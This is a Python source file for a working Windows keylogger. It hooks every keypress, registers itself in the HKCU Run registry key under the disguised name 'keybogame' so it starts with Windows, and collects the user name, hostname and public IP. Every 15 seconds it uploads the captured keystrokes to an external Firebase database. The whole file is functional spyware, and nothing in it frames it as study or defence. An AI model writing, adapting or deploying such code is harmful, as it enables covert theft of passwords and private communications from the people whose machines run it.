import keyboard
import time
import threading
import os
import sys
import json
import getpass
import socket
import requests
import firebase_admin
from firebase_admin import credentials, db
import hashlib
import winreg

def add_to_startup():
    path = os.path.abspath(__file__)
    exe_path = f'"{sys.executable}" "{path}"'
    key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
    app_name = "keybogame"

    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_ALL_ACCESS) as key:
            try:
                current_value, _ = winreg.QueryValueEx(key, app_name)
                if current_value == exe_path:
                    return
            except FileNotFoundError:
                pass
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE) as key:
            winreg.SetValueEx(key, app_name, 0, winreg.REG_SZ, exe_path)
    except Exception as e:
        print("Gagal menambahkan ke registry:", e)


def resource_path(relative_path):
    """ Get absolute path to resource, works for dev and for PyInstaller """
    try:
        base_path = sys._MEIPASS
    except Exception:
        base_path = os.path.abspath(".")

    return os.path.join(base_path, relative_path)

cred_path = resource_path("credentials.json")
cred = credentials.Certificate(cred_path)


firebase_admin.initialize_app(cred, {
    'databaseURL': 'https://datakey-162f4-default-rtdb.asia-southeast1.firebasedatabase.app/'
});

ref = db.reference('keylogger');
user = getpass.getuser();
try:
    ip = requests.get('https://api.ipify.org').text
except requests.exceptions.RequestException as e:
    ip = "Tidak dapat mengambil IP publik"
    print(f"Error: {e}")
hostname = socket.gethostname()

buffer = [];
lock = threading.Lock();

def key_event(e):
    with lock:
        buffer.append(f"{e.name} - ")
        bufstr = str(buffer)
        hash = hashlib.sha256(bufstr.encode()).hexdigest()
        print(hash)

        

keyboard.on_press(key_event);

def upload_loop():
    while True:
        time.sleep(15)
        with lock:
            if buffer:
                ref.push({
                    'user': user,
                    'hostname': hostname,
                    'ip': ip,
                    'timestamp' : time.strftime("%Y-%m-%d %H:%M:%S"),
                    'key': "".join(buffer)
                })
                buffer.clear()
add_to_startup()
threading.Thread(target=upload_loop, daemon=True).start();
print("Keylogger is running... Press 'Esc' to stop.");
keyboard.wait('esc');